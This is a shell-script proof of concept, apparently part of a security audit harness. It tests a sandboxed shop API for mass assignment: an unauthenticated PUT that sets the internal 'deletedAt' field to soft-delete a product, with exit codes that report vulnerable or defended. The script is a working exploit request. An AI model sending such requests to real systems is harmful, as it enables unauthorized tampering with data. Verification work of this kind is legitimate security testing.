#!/bin/sh
# G24 / A05 (+A01): persistence passes the whole request body to the ORM with no attribute
# allowlist — ProductModel.create(req.body) (routes/products.ts:18) and
# product.update(req.body) (routes/products.ts:29), the target resolved by
# findByPk(req.params.id) (routes/products.ts:24) with no owner/tenant scope. Any model
# attribute the client names is written, including internal ones the client should never set.
#
# This PoC mass-assigns the paranoid soft-delete column deletedAt through the unauthenticated
# PUT handler: a single request makes a seeded product vanish from the catalogue, with no
# dedicated delete endpoint and no authorization.
#
# exit 0 = product present before, absent after a PUT that only set an internal field
# exit 3 = injected internal field ignored / rejected (whole-body persistence not exploitable)
# exit 2 = preparation failure
# other  = broken
set -u
BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"
command -v curl >/dev/null 2>&1 || { echo "prep: curl missing"; exit 2; }
command -v jq   >/dev/null 2>&1 || { echo "prep: jq missing"; exit 2; }

pre=$(curl -s "$BASE/api/Products") || { echo "prep: list curl failed"; exit 2; }
before=$(printf '%s' "$pre" | jq -r '[.data[] | select(.id==1)] | length' 2>/dev/null)
[ "$before" = "1" ] || { echo "prep: seeded product id 1 not listed: $pre"; exit 2; }
echo "BEFORE: product id 1 present in GET /api/Products"

# Only an internal, server-managed attribute is supplied — nothing a client should control.
body='{"deletedAt":"2000-01-01 00:00:00.000 +00:00"}'
code=$(curl -s -o /tmp/g24.out -w '%{http_code}' -X PUT "$BASE/api/Products/1" \
  -H 'Content-Type: application/json' --data "$body") \
  || { echo "prep: put curl failed"; exit 2; }
echo "REQUEST  PUT $BASE/api/Products/1  body=$body"
echo "RESPONSE HTTP $code"

post=$(curl -s "$BASE/api/Products") || { echo "prep: reread curl failed"; exit 2; }
after=$(printf '%s' "$post" | jq -r '[.data[] | select(.id==1)] | length' 2>/dev/null)
echo "AFTER : product id 1 present count = $after"

if [ "$after" = "0" ]; then
  echo "VULNERABLE: client-supplied internal field deletedAt was mass-assigned via product.update(req.body) (routes/products.ts:29); whole-body persistence let an unauthenticated request soft-delete the product."
  exit 0
fi
echo "defense held: internal field not persisted (product still listed)"
exit 3
